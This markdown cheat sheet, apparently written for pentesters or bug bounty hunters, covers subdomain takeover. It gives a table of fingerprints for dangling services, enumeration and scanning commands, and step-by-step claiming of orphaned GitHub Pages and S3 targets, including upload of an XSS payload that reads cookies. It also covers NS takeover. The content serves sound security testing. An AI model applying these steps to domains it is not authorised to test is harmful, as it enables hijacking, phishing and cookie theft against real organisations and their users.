# 🌍 Subdomain Takeover

## Overview

Subdomain takeover occurs when a subdomain's DNS record points to an external service (GitHub Pages, Heroku, S3, etc.) that is no longer claimed. An attacker can claim that service and serve content on the victim's subdomain.

---

## How It Works

```
target.com DNS:
blog.target.com  →  CNAME  →  targetblog.github.io
                               (GitHub Pages repo deleted)

Attacker registers targetblog.github.io
→ Now controls content at blog.target.com
```

---

## Vulnerable Services (Fingerprints)

| Service | Fingerprint in Response |
|---|---|
| GitHub Pages | `There isn't a GitHub Pages site here.` |
| Heroku | `No such app` |
| AWS S3 | `NoSuchBucket` |
| Shopify | `Sorry, this shop is currently unavailable.` |
| Fastly | `Fastly error: unknown domain` |
| Pantheon | `404 error unknown site!` |
| Zendesk | `Help Center Closed` |
| Desk.com | `Sorry, We Couldn't Find That Page` |
| WordPress.com | `Do you want to register` |
| Ghost | `404 - Unknown` |
| Surge.sh | `project not found` |
| Netlify | `Not Found - Request ID` |
| Azure (various) | `404 Web Site not found` |
| Tumblr | `There's nothing here.` |
| Cargo | `404 Not Found` |

---

## Finding Vulnerable Subdomains

```bash
# Step 1: Enumerate all subdomains
subfinder -d target.com -o subs.txt
amass enum -passive -d target.com >> subs.txt

# Step 2: Check for dangling CNAMEs
# subjack
subjack -w subs.txt -t 100 -o subjack_results.txt -ssl -a

# nuclei templates
nuclei -l subs.txt -t nuclei-templates/takeovers/ -o takeovers.txt

# subzy
subzy run --targets subs.txt

# Step 3: Manual verification
dig blog.target.com CNAME
curl -v http://blog.target.com
# Look for service-specific error messages
```

---

## Exploitation Example (GitHub Pages)

```bash
# Verify: blog.target.com → CNAME → attackertarget.github.io

# 1. Create GitHub account with username that matches
# 2. Create repo: attackertarget/attackertarget.github.io
# 3. Enable GitHub Pages
# 4. blog.target.com now serves your content

# Or create a user org pages repo:
# Repo name: attackertarget.github.io
```

---

## Exploitation (AWS S3)

```bash
# Verify: assets.target.com → CNAME → target-assets.s3.amazonaws.com
curl http://assets.target.com
# Response: NoSuchBucket

# Create S3 bucket with exact same name
aws s3 mb s3://target-assets
aws s3 website s3://target-assets/ --index-document index.html

# Upload malicious content
echo "<script>alert(document.cookie)</script>" > index.html
aws s3 cp index.html s3://target-assets/ --acl public-read
```

---

## Impact

- **XSS / Cookie Theft** – Serve malicious JS on `subdomain.target.com` which can access cookies for the parent domain (if `domain=.target.com`)
- **Phishing** – Legitimate subdomain hosting a fake login page
- **Bypass CSP** – Whitelisted subdomain now attacker-controlled
- **Bypass CORS** – Same-origin reads from compromised subdomain
- **OAuth Redirect** – Redirect URI points to taken-over subdomain

---

## NS Takeover (Higher Impact)

If entire NS delegation points to expired service:

```bash
# Check NS records
dig NS target.com

# If NS servers are unregistered, register them
# Full DNS control over target.com
```

---

## Checklist

- [ ] Enumerate all subdomains (subfinder, amass, crt.sh)
- [ ] Run subjack / subzy / nuclei takeover templates
- [ ] Manually check each with `dig CNAME` + `curl`
- [ ] Look for service-specific error fingerprints
- [ ] Attempt to claim the service (GitHub, S3, Heroku, etc.)
- [ ] Demonstrate impact (XSS, phishing page, or cookie capture)
- [ ] Check NS records for NS takeover possibility

---

## References

- [Can I Take Over XYZ?](https://github.com/EdOverflow/can-i-take-over-xyz) – Huge vulnerable service list
- [subjack](https://github.com/haccer/subjack)
- [subzy](https://github.com/PentestPad/subzy)
- [HackTricks - Subdomain Takeover](https://book.hacktricks.xyz/pentesting-web/domain-subdomain-takeover)
